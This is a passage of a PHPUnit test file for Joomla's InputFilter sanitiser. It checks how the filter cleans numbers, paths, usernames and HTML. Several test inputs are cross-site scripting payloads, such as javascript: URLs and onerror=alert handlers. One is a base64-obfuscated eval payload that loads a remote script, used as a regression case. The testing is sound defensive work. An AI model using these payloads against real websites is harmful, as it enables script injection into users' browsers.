<?php
/**
 * @copyright  Copyright (C) 2005 - 2020 Open Source Matters, Inc. All rights reserved.
 * @license    GNU General Public License version 2 or later; see LICENSE
 */

namespace Joomla\Filter\Tests;

use Joomla\Filter\InputFilter;
use Joomla\Filter\Tests\Stubs\ArbitraryObject;
use PHPUnit\Framework\TestCase;

/**
 * Test class for Filter\InputFilter
 *
 * @since  1.0
 */
class InputFilterTest extends TestCase
{
	/**
	 * Produces the array of test cases common to all test runs.
	 *
	 * @return  array  Two dimensional array of test cases. Each row consists of three values
	 *                 The first is the type of input data, the second is the actual input data,
	 *                 the third is the expected result of filtering, and the fourth is
	 *                 the failure message identifying the source of the data.
	 */
	public function casesGeneric()
	{
		$input = '!"#$%&\'()*+,-./0123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\\]^_`' .
				 'abcdefghijklmnopqrstuvwxyz{|}~â‚¬â€šÆ’â€žâ€¦â€ â€¡Ë†â€°Å â€¹Å’Å½â€˜â€™â€œâ' .
				 '€�â€¢â€“â€”Ëœâ„¢Å¡â€ºÅ“Å¾Å¸Â¡Â¢Â£Â¤Â¥Â' .
				 '¦Â§Â¨Â©ÂªÂ«Â¬Â­Â®Â¯Â°Â±Â²Â³Â´ÂµÂ¶Â·' .
				 'Â¸Â¹ÂºÂ»Â¼Â½Â¾Â¿Ã€Ã�Ã‚ÃƒÃ„Ã…Ã†Ã‡ÃˆÃ‰ÃŠÃ‹' .
				 'ÃŒÃ�ÃŽÃ�Ã�Ã‘Ã’Ã“Ã”Ã•Ã–Ã—Ã˜Ã™ÃšÃ›ÃœÃ�ÃžÃ' .
				 'ŸÃ Ã¡Ã¢Ã£Ã¤Ã¥Ã¦Ã§Ã¨Ã©ÃªÃ«Ã¬Ã­Ã®Ã¯Ã' .
				 '°Ã±Ã²Ã³Ã´ÃµÃ¶Ã·Ã¸Ã¹ÃºÃ»Ã¼Ã½Ã¾Ã¿';

		return array(
			'int_01'                                                        => array(
				'int',
				$input,
				123456789,
				'From generic cases'
			),
			'integer'                                                       => array(
				'integer',
				$input,
				123456789,
				'From generic cases'
			),
			'int_02'                                                        => array(
				'int',
				'abc123456789abc123456789',
				123456789,
				'From generic cases'
			),
			'int_03'                                                        => array(
				'int',
				'123456789abc123456789abc',
				123456789,
				'From generic cases'
			),
			'int_04'                                                        => array(
				'int',
				'empty',
				0,
				'From generic cases'
			),
			'int_05'                                                        => array(
				'int',
				'ab-123ab',
				-123,
				'From generic cases'
			),
			'int_06'                                                        => array(
				'int',
				'-ab123ab',
				123,
				'From generic cases'
			),
			'int_07'                                                        => array(
				'int',
				'-ab123.456ab',
				123,
				'From generic cases'
			),
			'int_08'                                                        => array(
				'int',
				'456',
				456,
				'From generic cases'
			),
			'int_09'                                                        => array(
				'int',
				'-789',
				-789,
				'From generic cases'
			),
			'int_10'                                                        => array(
				'int',
				-789,
				-789,
				'From generic cases'
			),
			'int_11'                                                        => array(
				'int',
				'',
				0,
				'From generic cases'
			),
			'int_12'                                                        => array(
				'int',
				array(1, 3, 9),
				array(1, 3, 9),
				'From generic cases'
			),
			'int_13'                                                        => array(
				'int',
				array(1, 'ab-123ab', '-ab123.456ab'),
				array(1, -123, 123),
				'From generic cases'
			),
			'uint_1'                                                        => array(
				'uint',
				-789,
				789,
				'From generic cases'
			),
			'uint_2'                                                        => array(
				'uint',
				'',
				0,
				'From generic cases'
			),
			'uint_3'                                                        => array(
				'uint',
				array(-1, -3, -9),
				array(1, 3, 9),
				'From generic cases'
			),
			'uint_4'                                                        => array(
				'uint',
				array(1, 'ab-123ab', '-ab123.456ab'),
				array(1, 123, 123),
				'From generic cases'
			),
			'float_01'                                                      => array(
				'float',
				$input,
				123456789.0,
				'From generic cases'
			),
			'double'                                                        => array(
				'double',
				$input,
				123456789.0,
				'From generic cases'
			),
			'float_02'                                                      => array(
				'float',
				20.20,
				20.2,
				'From generic cases'
			),
			'float_03'                                                      => array(
				'float',
				'-38.123',
				-38.123,
				'From generic cases'
			),
			'float_04'                                                      => array(
				'float',
				'abc-12.456',
				-12.456,
				'From generic cases'
			),
			'float_05'                                                      => array(
				'float',
				'-abc12.456',
				12.456,
				'From generic cases'
			),
			'float_06'                                                      => array(
				'float',
				'abc-12.456abc',
				-12.456,
				'From generic cases'
			),
			'float_07'                                                      => array(
				'float',
				'abc-12 . 456',
				-12.0,
				'From generic cases'
			),
			'float_08'                                                      => array(
				'float',
				'abc-12. 456',
				-12.0,
				'From generic cases'
			),
			'float_09'                                                      => array(
				'float',
				'',
				0.0,
				'From generic cases'
			),
			'float_10'                                                      => array(
				'float',
				'27.3e-34',
				27.3e-34,
				'From generic cases'
			),
			'float_11'                                                      => array(
				'float',
				array(1.0, 3.1, 6.2),
				array(1.0, 3.1, 6.2),
				'From generic cases'
			),
			'float_13'                                                      => array(
				'float',
				array(1.0, 'abc-12. 456', 'abc-12.456abc'),
				array(1.0, -12.0, -12.456),
				'From generic cases'
			),
			'float_14'                                                      => array(
				'float',
				array(1.0, 'abcdef-7E-10', '+27.3E-34', '+27.3e-34'),
				array(1.0, -7E-10, 27.3E-34, 27.3e-34),
				'From generic cases'
			),
			'bool_0'                                                        => array(
				'bool',
				$input,
				true,
				'From generic cases'
			),
			'boolean'                                                       => array(
				'boolean',
				$input,
				true,
				'From generic cases'
			),
			'bool_1'                                                        => array(
				'bool',
				true,
				true,
				'From generic cases'
			),
			'bool_2'                                                        => array(
				'bool',
				false,
				false,
				'From generic cases'
			),
			'bool_3'                                                        => array(
				'bool',
				'',
				false,
				'From generic cases'
			),
			'bool_4'                                                        => array(
				'bool',
				0,
				false,
				'From generic cases'
			),
			'bool_5'                                                        => array(
				'bool',
				1,
				true,
				'From generic cases'
			),
			'bool_6'                                                        => array(
				'bool',
				null,
				false,
				'From generic cases'
			),
			'bool_7'                                                        => array(
				'bool',
				'false',
				true,
				'From generic cases'
			),
			'bool_8'                                                        => array(
				'bool',
				array('false', null, true, false, 1, 0, ''),
				array(true, false, true, false, true, false, false),
				'From generic cases'
			),
			'word_01'                                                       => array(
				'word',
				$input,
				'ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
				'From generic cases'
			),
			'word_02'                                                       => array(
				'word',
				null,
				'',
				'From generic cases'
			),
			'word_03'                                                       => array(
				'word',
				123456789,
				'',
				'From generic cases'
			),
			'word_04'                                                       => array(
				'word',
				'word123456789',
				'word',
				'From generic cases'
			),
			'word_05'                                                       => array(
				'word',
				'123456789word',
				'word',
				'From generic cases'
			),
			'word_06'                                                       => array(
				'word',
				'w123o4567r89d',
				'word',
				'From generic cases'
			),
			'word_07'                                                       => array(
				'word',
				array('w123o', '4567r89d'),
				array('wo', 'rd'),
				'From generic cases'
			),
			'alnum_01'                                                      => array(
				'alnum',
				$input,
				'0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
				'From generic cases'
			),
			'alnum_02'                                                      => array(
				'alnum',
				null,
				'',
				'From generic cases'
			),
			'alnum_03'                                                      => array(
				'alnum',
				'~!@#$%^&*()_+abc',
				'abc',
				'From generic cases'
			),
			'alnum_04'                                                      => array(
				'alnum',
				array('~!@#$%^abc', '&*()_+def'),
				array('abc', 'def'),
				'From generic cases'
			),
			'cmd_string'                                                    => array(
				'cmd',
				$input,
				'-.0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
				'From generic cases'
			),
			'cmd_array'                                                     => array(
				'cmd',
				array($input, $input),
				array(
					'-.0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
					'-.0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz'
				),
				'From generic cases'
			),
			'base64_string'                                                 => array(
				'base64',
				$input,
				'+/0123456789=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
				'From generic cases'
			),
			'base64_array'                                                  => array(
				'base64',
				array($input, $input),
				array(
					'+/0123456789=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
					'+/0123456789=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'
				),
				'From generic cases'
			),
			'array'                                                         => array(
				'array',
				array(1, 3, 6),
				array(1, 3, 6),
				'From generic cases'
			),
			'relative path'                                                 => array(
				'path',
				'images/system',
				'images/system',
				'From generic cases'
			),
			'path with double separator'                                    => array(
				'path',
				'images//system',
				'images/system',
				'From generic cases'
			),
			'url as path'                                                   => array(
				'path',
				'http://www.fred.com/josephus',
				'',
				'From generic cases'
			),
			'empty path'                                                    => array(
				'path',
				'',
				'',
				'From generic cases'
			),
			'absolute path'                                                 => array(
				'path',
				'/images/system',
				'/images/system',
				'From generic cases'
			),
			'path array'                                                    => array(
				'path',
				array('images/system', '/var/www/html/index.html'),
				array('images/system', '/var/www/html/index.html'),
				'From generic cases'
			),
			'long path'                                                     => array(
				'path',
				'/var/www/html/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf',
				'/var/www/html/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf',
				'From generic cases'
			),
			'double-dot path'                                               => array(
				'path',
				'/var/www/html/pub/diplom_labors/../2016_Elfimova_O_rpz.pdf',
				'/var/www/html/pub/diplom_labors/../2016_Elfimova_O_rpz.pdf',
				'From generic cases'
			),
			'windows path'                                                  => array(
				'path',
				'C:\Documents\Newsletters\Summer2018.pdf',
				'C:\Documents\Newsletters\Summer2018.pdf',
				'From generic cases'
			),
			'windows path lowercase drive letter'                           => array(
				'path',
				'c:\Documents\Newsletters\Summer2018.pdf',
				'c:\Documents\Newsletters\Summer2018.pdf',
				'From generic cases'
			),
			'windows path folder'                                           => array(
				'path',
				'C:\Documents\Newsletters',
				'C:\Documents\Newsletters',
				'From generic cases'
			),
			'windows path with lower case drive letter'                     => array(
				'path',
				'c:\Documents\Newsletters',
				'c:\Documents\Newsletters',
				'From generic cases'
			),
			'windows path with two drive letters'                           => array(
				'path',
				'CC:\Documents\Newsletters',
				'',
				'From generic cases'
			),
			'windows path without drive letter'                             => array(
				'path',
				'Documents\Newsletters',
				'Documents\Newsletters',
				'From generic cases'
			),
			'windows path with double separator'                            => array(
				'path',
				'C:\Documents\Newsletters\\Summer2018.pdf',
				'C:\Documents\Newsletters\Summer2018.pdf',
				'From generic cases'
			),
			'windows path with 2 times double separator'                    => array(
				'path',
				'C:\Documents\\Newsletters\\Summer2018.pdf',
				'C:\Documents\Newsletters\Summer2018.pdf',
				'From generic cases'
			),
			'windows path with 3 times double separator'                    => array(
				'path',
				'C:\\Documents\\Newsletters\\Summer2018.pdf',
				'C:\Documents\Newsletters\Summer2018.pdf',
				'From generic cases'
			),
			'windows path with /'                                           => array(
				'path',
				'C:\\Documents\\Newsletters/tmp',
				'C:\Documents\Newsletters\tmp',
				'From generic cases'
			),
			'windows path with 2 times /'                                   => array(
				'path',
				'C:\\Documents/Newsletters/tmp',
				'C:\Documents\Newsletters\tmp',
				'From generic cases'
			),
			'windows path with 3 times /'                                   => array(
				'path',
				'C:/Documents/Newsletters/tmp',
				'C:\Documents\Newsletters\tmp',
				'From generic cases'
			),
			'non-ascii path'                                                => array(
				'path',
				'εικόνες',
				'εικόνες',
				'From generic cases'
			),
			'symbol path'                                                   => array(
				'path',
				'#+-!$§%&()=,°;<>|',
				'#+-!$§%&()=,°;<>|',
				'From generic cases'
			),
			'abs numeric path'                                              => array(
				'path',
				'/8/86/86753/html/',
				'/8/86/86753/html/',
				'From generic cases'
			),
			'rel numeric path'                                              => array(
				'path',
				'8/86/86753/html/',
				'8/86/86753/html/',
				'From generic cases'
			),
			'user_01'                                                       => array(
				'username',
				'&<f>r%e\'d',
				'fred',
				'From generic cases'
			),
			'user_02'                                                       => array(
				'username',
				'fred',
				'fred',
				'From generic cases'
			),
			'user_03'                                                       => array(
				'username',
				array('&<f>r%e\'d', '$user69'),
				array('fred', '$user69'),
				'From generic cases'
			),
			'user_04'                                                       => array(
				'username',
				'фамилия',
				'фамилия',
				'From generic cases'
			),
			'user_05'                                                       => array(
				'username',
				'Φρεντ',
				'Φρεντ',
				'From generic cases'
			),
			'user_06'                                                       => array(
				'username',
				'محمد',
				'محمد',
				'From generic utf-8 multibyte cases'
			),
			'trim_01'                                                       => array(
				'trim',
				'nonbreaking nonbreaking',
				'nonbreaking nonbreaking',
				'From generic cases'
			),
			'trim_02'                                                       => array(
				'trim',
				'multi　multi',
				'multi　multi',
				'From generic cases'
			),
			'trim_03'                                                       => array(
				'trim',
				array('nonbreaking nonbreaking', 'multi　multi'),
				array('nonbreaking nonbreaking', 'multi　multi'),
				'From generic cases'
			),
			'trim_04'                                                       => array(
				'trim',
				array('Saccà', 'Saccà'),
				array('Saccà', 'Saccà'),
				'CMS issue 6803'
			),
			'string_01'                                                     => array(
				'string',
				'123.567',
				'123.567',
				'From generic cases'
			),
			'string_single_quote'                                           => array(
				'string',
				"this is a 'test' of ?",
				"this is a 'test' of ?",
				'From generic cases'
			),
			'string_double_quote'                                           => array(
				'string',
				'this is a "test" of "double" quotes',
				'this is a "test" of "double" quotes',
				'From generic cases'
			),
			'string_odd_double_quote'                                       => array(
				'string',
				'this is a "test of "odd number" of quotes',
				'this is a "test of "odd number" of quotes',
				'From generic cases'
			),
			'string_odd_mixed_quote'                                        => array(
				'string',
				'this is a "test\' of "odd number" of quotes',
				'this is a "test\' of "odd number" of quotes',
				'From generic cases'
			),
			'string_array'                                                  => array(
				'string',
				array('this is a "test\' of "odd number" of quotes', 'executed in an array'),
				array('this is a "test\' of "odd number" of quotes', 'executed in an array'),
				'From generic cases'
			),
			'HTML script tag'                                               => array(
				'raw',
				'<script type="text/javascript">alert("foo");</script>',
				'<script type="text/javascript">alert("foo");</script>',
				'From generic cases'
			),
			'nested HTML tags'                                              => array(
				'raw',
				'<p>This is a test of a html <b>snippet</b></p>',
				'<p>This is a test of a html <b>snippet</b></p>',
				'From generic cases'
			),
			'numeric string'                                                => array(
				'raw',
				'0123456789',
				'0123456789',
				'From generic cases'
			),
			'issue#38'                                                      => array(
				'raw',
				1,
				1,
				'From generic cases'
			),
			'unknown_01'                                                    => array(
				'',
				'123.567',
				'123.567',
				'From generic cases'
			),
			'unknown_02'                                                    => array(
				'',
				array(1, 3, 9),
				array('1', '3', '9'),
				'From generic cases'
			),
			'unknown_03'                                                    => array(
				'',
				array("key" => "Value", "key2" => "This&amp;That"),
				array("key" => "Value", "key2" => "This&That"),
				'From generic cases'
			),
			'unknown_04'                                                    => array(
				'',
				12.6,
				'12.6',
				'From generic cases'
			),
			'tag_01'                                                        => array(
				'',
				'<em',
				'em',
				'From generic cases'
			),
			'Kill script'                                                   => array(
				'',
				'<img src="javascript:alert();" />',
				'<img />',
				'From generic cases'
			),
			'Nested tags'                                                   => array(
				'',
				'<em><strong>Fred</strong></em>',
				'<em><strong>Fred</strong></em>',
				'From generic cases'
			),
			'Nested tags 02'                                                => array(
				'',
				'<em><strong>Φρεντ</strong></em>',
				'<em><strong>Φρεντ</strong></em>',
				'From generic cases'
			),
			'Nested tags with utf-8 multibyte persian characters'           => array(
				'',
				'<em><strong>محمد</strong></em>',
				'<em><strong>محمد</strong></em>',
				'From generic utf-8 multibyte cases'
			),
			'Malformed Nested tags'                                         => array(
				'',
				'<em><strongFred</strong></em>',
				'<em>strongFred</strong></em>',
				'From generic cases'
			),
			'Malformed Nested tags with utf-8 multibyte persian characters' => array(
				'',
				'<em><strongمحمد</strong></em>',
				'<em>strongمحمد</strong></em>',
				'From generic utf-8 multibyte cases'
			),
			'Unquoted Attribute Without Space'                              => array(
				'',
				'<img height=300>',
				'<img height="300" />',
				'From generic cases'
			),
			'Unquoted Attribute'                                            => array(
				'',
				'<img height=300 />',
				'<img height="300" />',
				'From generic cases'
			),
			'Single quoted Attribute'                                       => array(
				'',
				'<img height=\'300\' />',
				'<img height="300" />',
				'From generic cases'
			),
			'Attribute is zero'                                             => array(
				'',
				'<img height=0 />',
				'<img height="0" />',
				'From generic cases'
			),
			'Attribute value missing'                                       => array(
				'',
				'<img height= />',
				'<img height="" />',
				'From generic cases'
			),
			'Attribute without ='                                           => array(
				'',
				'<img height="300" ismap />',
				'<img height="300" />',
				'From generic cases'
			),
			'Bad Attribute Name'                                            => array(
				'',
				'<br 3bb />',
				'<br />',
				'From generic cases'
			),
			'Bad Tag Name'                                                  => array(
				'',
				'<300 />',
				'',
				'From generic cases'
			),
			'tracker9725'                                                   => array(
				'string',
				'<img class="one two" />',
				'<img class="one two" />',
				'Test for recursion with single tags - From generic cases'
			),
			'missing_quote'                                                 => array(
				'string',
				'<img height="123 />',
				'img height="123 /&gt;"',
				'From generic cases'
			),
		);
	}

	/**
	 * Produces the array of test cases for the Clean Text test run.
	 *
	 * @return  array  Two dimensional array of test cases. Each row consists of two values
	 *                 The first is the input data for the test run,
	 *                 and the second is the expected result of filtering.
	 */
	public function casesCleanText()
	{
		$cases = array(
			'case_1'   => array(
				'',
				''
			),
			'script_0' => array(
				'<script>alert(\'hi!\');</script>',
				''
			)
		);
		$tests = $cases;

		return $tests;
	}

	/**
	 * Produces the array of test cases for plain Whitelist test run.
	 *
	 * @return  array  Two dimensional array of test cases. Each row consists of three values
	 *                 The first is the type of input data, the second is the actual input data,
	 *                 the third is the expected result of filtering, and the fourth is
	 *                 the failure message identifying the source of the data.
	 */
	public function whitelist()
	{
		$casesSpecific = array(
			'Kill script'                                                   => array(
				'',
				'<img src="javascript:alert();" />',
				'',
				'From specific cases'
			),
			'Nested tags'                                                   => array(
				'',
				'<em><strong>Fred</strong></em>',
				'Fred',
				'From specific cases'
			),
			'Nested tags 02'                                                => array(
				'',
				'<em><strong>Φρεντ</strong></em>',
				'Φρεντ',
				'From specific cases'
			),
			'Nested tags with utf-8 multibyte persian characters'           => array(
				'',
				'<em><strong>محمد</strong></em>',
				'محمد',
				'From specific utf-8 multibyte cases'
			),
			'Malformed Nested tags'                                         => array(
				'',
				'<em><strongFred</strong></em>',
				'strongFred',
				'From specific cases'
			),
			'Malformed Nested tags with utf-8 multibyte persian characters' => array(
				'',
				'<em><strongمحمد</strong></em>',
				'strongمحمد',
				'From specific utf-8 multibyte cases'
			),
			'Unquoted Attribute Without Space'                              => array(
				'',
				'<img height=300>',
				'',
				'From specific cases'
			),
			'Unquoted Attribute'                                            => array(
				'',
				'<img height=300 />',
				'',
				'From specific cases'
			),
			'Single quoted Attribute'                                       => array(
				'',
				'<img height=\'300\' />',
				'',
				'From specific cases'
			),
			'Attribute is zero'                                             => array(
				'',
				'<img height=0 />',
				'',
				'From specific cases'
			),
			'Attribute value missing'                                       => array(
				'',
				'<img height= />',
				'',
				'From specific cases'
			),
			'Attribute without ='                                           => array(
				'',
				'<img height="300" ismap />',
				'',
				'From specific cases'
			),
			'Bad Attribute Name'                                            => array(
				'',
				'<br 300 />',
				'',
				'From specific cases'
			),
			'tracker9725'                                                   => array(
				// Test for recursion with single tags
				'string',
				'<img class="one two" />',
				'',
				'From specific cases'
			),
			'tracker24258'                                                  => array(
				// Test for recursion on attributes
				'string',
				'<scrip &nbsp; t>alert(\'test\');</scrip t>',
				'alert(\'test\');',
				'From generic cases'
			),
			'Attribute with dash'                                           => array(
				'string',
				'<img data-value="1" />',
				'',
				'From generic cases'
			),
		);
		$tests         = array_merge($this->casesGeneric(), $casesSpecific);

		return $tests;
	}

	/**
	 * Execute a test case on clean() called as member with default filter settings (whitelist - no html).
	 *
	 * @param   string  $type       The type of input
	 * @param   string  $data       The input
	 * @param   string  $expected   The expected result for this test.
	 * @param   string  $caseGroup  The failure message identifying source of test case.
	 *
	 * @return  void
	 *
	 * @dataProvider whitelist
	 */
	public function testCleanByCallingMember($type, $data, $expected, $caseGroup)
	{
		$filter = new InputFilter;
		$actual = $filter->clean($data, $type);

		$message = sprintf(
			"expected: (%s) %s\nactual:   (%s) %s\n(%s)",
			gettype($expected),
			print_r($expected, true),
			gettype($actual),
			print_r($actual, true),
			$caseGroup
		);

		$this->assertSame($expected, $actual, $message);
	}

	/**
	 * Produces the array of test cases for the Whitelist img tag test run.
	 *
	 * @return  array  Two dimensional array of test cases. Each row consists of three values
	 *                 The first is the type of input data, the second is the actual input data,
	 *                 the third is the expected result of filtering, and the fourth is
	 *                 the failure message identifying the source of the data.
	 */
	public function whitelistImg()
	{
		$security20110329bString = "<img src='<img src='/onerror=eval" .
								   "(atob(/KGZ1bmN0aW9uKCl7dHJ5e3ZhciBkPWRvY3VtZW50LGI9ZC5ib2R5LHM9ZC5jcmVhdGVFbGVtZW50KCdzY3JpcHQnKTtzLnNldEF0dHJpYnV0ZSgnc3J" .
								   "jJywnaHR0cDovL2hhLmNrZXJzLm9yZy94c3MuanMnKTtiLmFwcGVuZENoaWxkKHMpO31jYXRjaChlKXt9fSkoKTs=/.source))//'/> ";

		$casesSpecific = array(
			'Kill script'                                                   => array(
				'',
				'<img src="javascript:alert();" />',
				'<img />',
				'From specific cases'
			),
			'Nested tags'                                                   => array(
				'',
				'<em><strong>Fred</strong></em>',
				'Fred',
				'From specific cases'
			),
			'Nested tags 02'                                                => array(
				'',
				'<em><strong>Φρεντ</strong></em>',
				'Φρεντ',
				'From specific cases'
			),
			'Nested tags with utf-8 multibyte persian characters'           => array(
				'',
				'<em><strong>محمد</strong></em>',
				'محمد',
				'From specific utf-8 multibyte cases'
			),
			'Malformed Nested tags'                                         => array(
				'',
				'<em><strongFred</strong></em>',
				'strongFred',
				'From specific cases'
			),
			'Malformed Nested tags with utf-8 multibyte persian characters' => array(
				'',
				'<em><strongمحمد</strong></em>',
				'strongمحمد',
				'From specific utf-8 multibyte cases'
			),
			'Unquoted Attribute Without Space'                              => array(
				'',
				'<img height=300>',
				'<img />',
				'From specific cases'
			),
			'Unquoted Attribute'                                            => array(
				'',
				'<img height=300 />',
				'<img />',
				'From specific cases'
			),
			'Single quoted Attribute'                                       => array(
				'',
				'<img height=\'300\' />',
				'<img />',
				'From specific cases'
			),
			'Attribute is zero'                                             => array(
				'',
				'<img height=0 />',
				'<img />',
				'From specific cases'
			),
			'Attribute value missing'                                       => array(
				'',
				'<img height= />',
				'<img />',
				'From specific cases'
			),
			'Attribute without ='                                           => array(
				'',
				'<img height="300" ismap />',
				'<img />',
				'From specific cases'
			),
			'Bad Attribute Name'                                            => array(
				'',
				'<br 300 />',
				'',
				'From specific cases'
			),
			'tracker9725'                                                   => array(
				// Test for recursion with single tags
				'string',
				'<img class="one two" />',
				'<img />',
				'From specific cases'
			),
			'security_20110329a'                                            => array(
				'string',
				"<img src='<img src='///'/> ",
				'<img /> ',
				'From specific cases'
			),
			'security_20110329b'                                            => array(
				'string',
				$security20110329bString,
				'<img /> ',
				'From specific cases'
			),
			'hanging_quote'                                                 => array(
				'string',
				"<img src=\' />",
				'<img />',
				'From specific cases'
			),
			'hanging_quote2'                                                => array(
				'string',
				'<img src slkdjls " this is "more " stuff',
				'img src slkdjls " this is "more " stuff',
				'From specific cases'
			),
			'hanging_quote3'                                                => array(
				'string',
				"<img src=\"\'\" />",
				'<img />',
				'From specific cases'
			),
			'Attribute with dash'                                           => array(
				'string',
				'<img data-value="1" />',
				'<img />',
				'From generic cases'
			),
		);
		$tests         = array_merge($this->casesGeneric(), $casesSpecific);

		return $tests;
	}

	/**
	 * Execute a test case on clean() called as member with custom filter settings (whitelist).
	 *
	 * @param   string  $type     The type of input
	 * @param   string  $data     The input
	 * @param   string  $expect   The expected result for this test.
	 * @param   string  $message  The failure message identifying the source of the test case.
	 *
	 * @return  void
	 *
	 * @dataProvider whitelistImg
	 */
	public function testCleanWithImgWhitelisted($type, $data, $expect, $message)
	{
		$filter = new InputFilter(array('img'), null, 0, 0);
		$this->assertThat(
			$filter->clean($data, $type),
			$this->equalTo($expect),
			$message
		);
	}

	/**
	 * Produces the array of test cases for the Whitelist class attribute test run.
	 *
	 * @return  array  Two dimensional array of test cases. Each row consists of three values
	 *                 The first is the type of input data, the second is the actual input data,
	 *                 the third is the expected result of filtering, and the fourth is
	 *                 the failure message identifying the source of the data.
	 */
	public function whitelistClass()
	{
		$casesSpecific = array(
			'Kill script'                                                   => array(
				'',
				'<img src="javascript:alert();" />',
				'',
				'From specific cases'
			),
			'Nested tags'                                                   => array(
				'',
				'<em><strong>Fred</strong></em>',
				'Fred',
				'From specific cases'
			),
			'Nested tags 02'                                                => array(
				'',
				'<em><strong>Φρεντ</strong></em>',
				'Φρεντ',
				'From specific cases'
			),
			'Nested tags with utf-8 multibyte persian characters'           => array(
				'',
				'<em><strong>محمد</strong></em>',
				'محمد',
				'From specific utf-8 multibyte cases'
			),
			'Malformed Nested tags'                                         => array(
				'',
				'<em><strongFred</strong></em>',
				'strongFred',
				'From specific cases'
			),
			'Malformed Nested tags with utf-8 multibyte persian characters' => array(
				'',
				'<em><strongمحمد</strong></em>',
				'strongمحمد',
				'From specific utf-8 multibyte cases'
			),
			'Unquoted Attribute Without Space'                              => array(
				'',
				'<img height=300>',
				'',
				'From specific cases'
			),
			'Unquoted Attribute'                                            => array(
				'',
				'<img height=300 />',
				'',
				'From specific cases'
			),
			'Single quoted Attribute'                                       => array(
				'',
				'<img height=\'300\' />',
				'',
				'From specific cases'
			),
			'Attribute is zero'                                             => array(
				'',
				'<img height=0 />',
				'',
				'From specific cases'
			),
			'Attribute value missing'                                       => array(
				'',
				'<img height= />',
				'',
				'From specific cases'
			),
			'Attribute without ='                                           => array(
				'',
				'<img height="300" ismap />',
				'',
				'From specific cases'
			),
			'Bad Attribute Name'                                            => array(
				'',
				'<br 300 />',
				'',
				'From specific cases'
			),
			'tracker9725'                                                   => array(
				// Test for recursion with single tags
				'string',
				'<img class="one two" />',
				'',
				'From specific cases'
			),
			'Attribute with dash'                                           => array(
				'string',
				'<img data-value="1" />',
				'',
				'From generic cases'
			),
		);
		$tests         = array_merge($this->casesGeneric(), $casesSpecific);

		return $tests;
	}

	/**
	 * Execute a test case on clean() called as member with custom filter settings (whitelist).
	 *
	 * @param   string  $type     The type of input
	 * @param   string  $data     The input
	 * @param   string  $expect   The expected result for this test.
	 * @param   string  $message  The failure message identifying the source of the test case.
	 *
	 * @return  void
	 *
	 * @dataProvider whitelistClass
	 */
	public function testCleanWithClassWhitelisted($type, $data, $expect, $message)
	{
		$filter = new InputFilter(null, array('class'), 0, 0);
		$this->assertThat(
			$filter->clean($data, $type),
			$this->equalTo($expect),
			$message
		);
	}

	/**
	 * Produces the array of test cases for the Whitelist class attribute img tag test run.
	 *
	 * @return  array  Two dimensional array of test cases. Each row consists of three values
	 *                 The first is the type of input data, the second is the actual input data,
	 *                 the third is the expected result of filtering, and the fourth is
	 *                 the failure message identifying the source of the data.
	 */
	public function whitelistClassImg()
	{
		$casesSpecific = array(
			'Kill script'                                                   => array(
				'',
				'<img src="javascript:alert();" />',
				'<img />',
				'From specific cases'
			),
			'Nested tags'                                                   => array(
				'',
				'<em><strong>Fred</strong></em>',
				'Fred',
				'From specific cases'
			),
			'Nested tags 02'                                                => array(
				'',
				'<em><strong>Φρεντ</strong></em>',
				'Φρεντ',
				'From specific cases'
			),
			'Nested tags with utf-8 multibyte persian characters'           => array(
				'',
				'<em><strong>محمد</strong></em>',
				'محمد',
				'From specific utf-8 multibyte cases'
			),
			'Malformed Nested tags'                                         => array(
				'',
				'<em><strongFred</strong></em>',
				'strongFred',
				'From specific cases'
			),
			'Malformed Nested tags with utf-8 multibyte persian characters' => array(
				'',
				'<em><strongمحمد</strong></em>',
				'strongمحمد',
				'From specific utf-8 multibyte cases'
			),
			'Malformed Tag with RIGHT DOUBLE QUOTATION MARK' => array(
				'',
				'style="background:url()’”><img src=x onerror=alert(1) x=<a href="test">test</a>',
				'style="background:url()’”>img src=x onerror=alert(1) x=test',
				'From specific utf-8 multibyte cases',
			),
			'UTF8offset' => array(
				'',
				"\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\"><img src=x onerror=alert(1)>",
				"\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\"><img />",
				'From specific utf-8 multibyte cases',
			),
			'Unquoted Attribute Without Space'                              => array(
				'',
				'<img class=myclass height=300 >',
				'<img class="myclass" />',
				'From specific cases'
			),
			'Unquoted Attribute'                                            => array(
				'',
				'<img class = myclass  height = 300/>',
				'<img />',
				'From specific cases'
			),
			'Single quoted Attribute'                                       => array(
				'',
				'<img class=\'myclass\' height=\'300\' />',
				'<img class="myclass" />',
				'From specific cases'
			),
			'Attribute is zero'                                             => array(
				'',
				'<img class=0 height=0 />',
				'<img class="0" />',
				'From specific cases'
			),
			'Attribute value missing'                                       => array(
				'',
				'<img class= height= />',
				'<img class="" />',
				'From specific cases'
			),
			'Attribute without ='                                           => array(
				'',
				'<img ismap class />',
				'<img />',
				'From specific cases'
			),
			'Bad Attribute Name'                                            => array(
				'',
				'<br 300 />',
				'',
				'From specific cases'
			),
			'tracker9725'                                                   => array(
				// Test for recursion with single tags
				'string',
				'<img class="one two" />',
				'<img class="one two" />',
				'From specific cases'
			),
			'class with no ='                                               => array(
				// Test for recursion with single tags
				'string',
				'<img class />',
				'<img />',
				'From specific cases'
			),
			'Attribute with dash'                                           => array(
				'string',
				'<img data-value="1" />',
				'<img />',
				'From generic cases'
			),
		);
		$tests         = array_merge($this->casesGeneric(), $casesSpecific);

		return $tests;
	}

	/**
	 * Execute a test case on clean() called as member with custom filter settings (whitelist).
	 *
	 * @param   string  $type     The type of input
	 * @param   string  $data     The input
	 * @param   string  $expect   The expected result for this test.
	 * @param   string  $message  The failure message identifying the source of the test case.
	 *
	 * @return  void
	 *
